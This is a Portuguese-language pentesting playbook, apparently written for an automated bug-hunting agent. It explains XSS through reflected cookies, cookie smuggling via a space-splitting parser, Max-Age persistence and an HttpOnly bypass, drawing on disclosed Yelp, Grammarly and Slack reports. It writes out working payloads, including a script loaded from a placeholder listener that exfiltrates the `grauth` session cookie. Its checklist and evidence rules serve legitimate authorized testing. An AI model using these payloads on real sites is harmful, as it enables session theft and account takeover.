---
title: XSS — Cookies refletidos e cookie smuggling
tags: [xss, cookie, smuggling, noscript, httponly, max-age, stored, yelp, grammarly]
upstream: hexbrainai.com (HackerOne #2010530 Yelp, #534450 Grammarly, #146336 Slack)
---

# XSS — cookies refletidos e cookie smuggling

> Uma classe fácil de ignorar: **valores de cookie refletidos no HTML/JS sem
> escape**, combinados com um endpoint que permite **gravar cookies arbitrários**
> ou com um **parser de cookie quebrado**. Transforma um "self-XSS" em XSS
> persistente e, às vezes, contorna `HttpOnly`.

## Quando usar

- A página reflete cookies de estado/rastreamento em `<script>`, `data-*`,
  `<img src>`, `window.*` ou dentro de `<noscript>`.
- Existe parâmetro que responde com `Set-Cookie` controlado (`?canary=`) ou
  endpoint `setCookie`/`/cookies?name=`.
- Você já tem um XSS e precisa de **persistência** ou de atingir cookie `HttpOnly`.

## 1. Por que cookie é vetor

Muitas apps refletem cookies diretamente no HTML:

```html
<script>window.ySitRepParams = {"guvo":"VALOR_DO_COOKIE", ...};</script>
```

Se o valor não é escapado, `</script><script>alert(93471)</script>` quebra o
contexto. O desafio é **colocar um valor controlado no cookie da vítima**.

## 2. Vetor A — endpoint que grava cookies

Procure um parâmetro que responda com `Set-Cookie` controlado:

```http
GET /?canary=asdf HTTP/1.1
→ Set-Cookie: yelpmainpaastacanary=asdf; Domain=.yelp.com; Path=/; Secure; SameSite=Lax
```

Agora você controla **um** cookie. Se o refletido for outro (`guvo`), é preciso
"contrabandear" um dentro do outro (seção 3).

## 3. Cookie smuggling por parser quebrado

O backend do Yelp separava cookies por **espaço** em vez de `;`. Enviar
`Cookie: a=1 b=2;` era lido como dois cookies. Logo:

```
https://www.yelp.com/?canary=asdf%20guvo%3D%3C%2Fscript%3E%3Cscript%3Ealert%2893471%29%3C%2Fscript%3E
```

gera:

```
Set-Cookie: yelpmainpaastacanary=asdf guvo=</script><script>alert(93471)</script>; ...
```

O backend relê e "vê" `guvo` com o payload → reflete e executa.

## 4. Persistência com `Max-Age`

Injete atributos no próprio valor para o cookie não expirar:

```
...guvo%3D%3C%2Fscript%3E%3Cscript%3E...%3C%2Fscript%3E%3B%20Max%2DAge%3D99999999
```

O cookie fica meses no navegador e o XSS dispara em toda visita. Para a vítima,
basta **uma** visita ao seu link.

## 5. `<noscript>` sem escape + bypass de `HttpOnly`

No Grammarly, `gnar_containerId` era refletido em dois lugares: num `<img src>`
**codificado** (seguro) e num `<img>` dentro de `<noscript>` **sem codificação**:

```js
gnar_containerId = "</noscript><script/src='https://LISTENER/poc.js'></scr" + "ipt><noscript>"
```

O endpoint `POST gnar.grammarly.com/cookies?name=..&value=..&maxAge=..` gravava o
cookie em `*.grammarly.com`. Como o cookie de sessão (`grauth`) era `HttpOnly`,
o `poc.js` **não lia `document.cookie`** — fazia `GET /cookies?name=grauth`
**com `withCredentials`** e exfiltrava a resposta. Um endpoint que **devolve** o
valor de cookies `HttpOnly` contorna a proteção.

> Procure `GET /cookies?name=`, `getCookie`, `?name=` que retornem o valor.
> Combine com reflexão de cookie → roubo de sessão mesmo com `HttpOnly`.

## 6. Parâmetro de hash → JS de terceiros

O Slack usava `live.js` (Convertro) que lia `location.hash` (`cvo_sid1`) e montava
JS. Injetando um segundo parâmetro (`typ`) quebrava a string:

```
https://slack.com/is#?cvo_sid1=111&typ=55577]")%3balert(document.cookie)%3b//
```

Detalhes: `&` pode virar `\u0026` em contexto JS; `;` costuma ser filtrado → use
`%3b`. Para encoding de string JS, ver `xss-bypass-encoding-js`.

## 7. Checklist

- [ ] Cookies refletidos em `<script>`, `data-*`, `<img src>`, `<noscript>`, `window.*`.
- [ ] Parâmetro `?param=` que responde `Set-Cookie` controlado.
- [ ] Endpoint `setCookie`/`/cookies?name=` que grava cookies arbitrários.
- [ ] Parser de cookie separa por espaço (smuggling)?
- [ ] `Max-Age`/`Expires` injetáveis no valor.
- [ ] Endpoint que **retorna** valor de cookie (bypass de `HttpOnly`).
- [ ] Contexto codificado (seguro) vs `<noscript>`/`innerHTML` (inseguro).

## Evidência mínima (`record_finding`)

- `evidence`: `Set-Cookie` controlado **e** o HTML refletindo o payload.
- `control_evidence`: o mesmo cookie com valor inócuo, sem o payload refletido.
- `impact`: se contornou `HttpOnly`, mostre a resposta do endpoint de cookie
  (redigida) e a sessão resultante.

## Cobertura (`record_coverage`)

- `cookie-refletido` — qual cookie e em qual contexto?
- `set-cookie` — parâmetro/endpoint que grava cookie?
- `smuggling` — parser quebrado explorado?
- `httponly-bypass` — endpoint que devolve cookie `HttpOnly`?

## Falsos positivos e kill signals

- Cookie refletido mas **codificado** em todos os contextos → sem injeção.
- `Set-Cookie` só para um cookie **não** refletido e sem smuggling possível →
  sem XSS (no máximo cookie tossing).
- `HttpOnly` presente e **nenhum** endpoint devolve o valor → sem bypass; limite
  o impacto a CSRF-via-XSS (`xss-exfiltracao-e-impacto`).
- Valor refletido só em comentário HTML ou `textContent`.

## Orçamento e parada

- Primeiro confirme **reflexão** do cookie; depois procure o endpoint de escrita.
- Um cookie refletido + um caminho de escrita basta; não teste todos os cookies.
- Se o único cookie refletido é `HttpOnly` e não há endpoint de leitura, registre
  a limitação e siga.
